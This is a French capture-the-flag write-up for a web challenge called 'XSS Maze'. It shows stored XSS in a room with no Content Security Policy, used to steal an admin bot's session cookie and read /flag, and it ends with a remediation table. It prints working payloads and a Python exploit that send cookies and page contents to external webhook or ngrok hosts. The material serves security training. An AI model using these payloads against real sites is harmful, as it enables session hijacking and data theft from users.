# XSS Maze

| Champ | Valeur |
|-------|--------|
| **Catégorie** | Web |
| **Points** | 350 |
| **Difficulté** | HARD |
| **Auteur** | 610s |

## Description

Application web multi-rooms avec une **CSP (Content Security Policy) dynamique** qui varie selon la room. L'objectif est de trouver la room avec une CSP permissive, injecter un payload XSS, et voler le cookie de session du bot admin pour accéder à l'endpoint `/flag`.

## Reconnaissance

### Cartographie des rooms

```bash
# Enumérer les rooms
curl -s http://ctf.ndh.local/ | grep -oP 'room[0-9]+'

# Inspecter les headers CSP de chaque room
for i in $(seq 1 10); do
    echo "=== Room $i ==="
    curl -sI "http://ctf.ndh.local/room/$i" | grep -i content-security-policy
done
```

### Résultats CSP par room

| Room | CSP |
|------|-----|
| room1 | `default-src 'self'; script-src 'nonce-XXXX'` |
| room2 | `default-src 'self'` |
| room3 | **(aucune CSP)** ← **vulnérable** |
| room4 | `default-src 'self'; script-src 'unsafe-inline'` |
| room5 | `default-src 'none'` |

Room 3 : pas de CSP → tout script inline est autorisé.

### Analyse du formulaire de commentaires

```bash
# Tester la réflexion XSS basique
curl -X POST "http://ctf.ndh.local/room/3/comment" \
  -d "content=<script>alert(1)</script>" \
  -c cookies.txt

# Vérifier la réponse dans la page de commentaires
curl -s "http://ctf.ndh.local/room/3/comments" -c cookies.txt | grep -i script
```

## Exploitation

### Phase 1 - Vérifier l'injection XSS

```bash
# Payload de test minimal
curl -X POST "http://ctf.ndh.local/room/3/comment" \
  -d 'content=<img src=x onerror=fetch("https://webhook.site/XXXX?c="+document.cookie)>' \
  -c cookies.txt
```

### Phase 2 - Préparer le serveur d'exfiltration

```bash
# Option 1 : serveur local avec ngrok
python3 -m http.server 8888 &
ngrok http 8888
# → URL publique : https://abc123.ngrok.io

# Option 2 : webhook.site (plus simple)
# → https://webhook.site/UNIQUE_ID
```

### Phase 3 - Payload XSS complet

```python
#!/usr/bin/env python3
"""
Exploit - XSS Maze (NDH CTF)
Injection XSS dans room3 pour voler le cookie admin.
"""

import requests
import time

TARGET   = 'http://ctf.ndh.local'
EXFIL    = 'https://your-webhook.site/UNIQUE_ID'   # remplacer

session = requests.Session()

# Payload : voler le cookie et l'envoyer vers le serveur d'exfiltration
payload = f'''<script>
var i = new Image();
i.src = "{EXFIL}?cookie=" + encodeURIComponent(document.cookie);
document.body.appendChild(i);
</script>'''

# Poster le commentaire dans room3
resp = session.post(
    f'{TARGET}/room/3/comment',
    data={'content': payload}
)
print(f"[*] Commentaire posté : HTTP {resp.status_code}")

# Déclencher la visite du bot admin (si endpoint disponible)
resp2 = session.post(
    f'{TARGET}/report',
    data={'url': f'{TARGET}/room/3/comments'}
)
print(f"[*] Rapport envoyé au bot : HTTP {resp2.status_code}")

print(f"\n[*] Surveiller {EXFIL} pour le cookie admin...")
print("[*] Attendre ~10 secondes que le bot visite la room...")
time.sleep(15)
```

### Phase 4 - Utiliser le cookie pour obtenir le flag

```python
# Après réception du cookie admin sur le serveur d'exfiltration :
ADMIN_COOKIE = 'session=eyJhbGciOiJIUzI1NiJ9...'   # valeur reçue

r = requests.get(
    f'{TARGET}/flag',
    cookies={'session': ADMIN_COOKIE}
)
print(f"[+] Flag : {r.text}")
```

## Variante : room4 avec `unsafe-inline`

```bash
# Room 4 a : script-src 'unsafe-inline' → scripts inline autorisés
# Mais default-src 'self' → les images vers des domaines externes sont bloquées
# Utiliser fetch() vers le domaine cible

curl -X POST "http://ctf.ndh.local/room/4/comment" \
  -d 'content=<script>fetch("http://ctf.ndh.local/flag",{credentials:"include"}).then(r=>r.text()).then(t=>fetch("https://webhook.site/XXXX?f="+btoa(t)))</script>'
```

## Remédiation

| Problème | Solution |
|----------|----------|
| Pas de CSP sur room3 | Appliquer `Content-Security-Policy: default-src 'self'` sur toutes les routes |
| Cookie sans HttpOnly | Ajouter `HttpOnly` au cookie de session → inaccessible via `document.cookie` |
| Cookie sans SameSite | Ajouter `SameSite=Strict` ou `SameSite=Lax` |
| XSS non filtré | Encoder les sorties HTML côté serveur (htmlspecialchars) |

## Outils utilisés

- Burp Suite
- curl
- Python 3 (`requests`)
- webhook.site (exfiltration)

## Flag

```text
NDH{...}
```
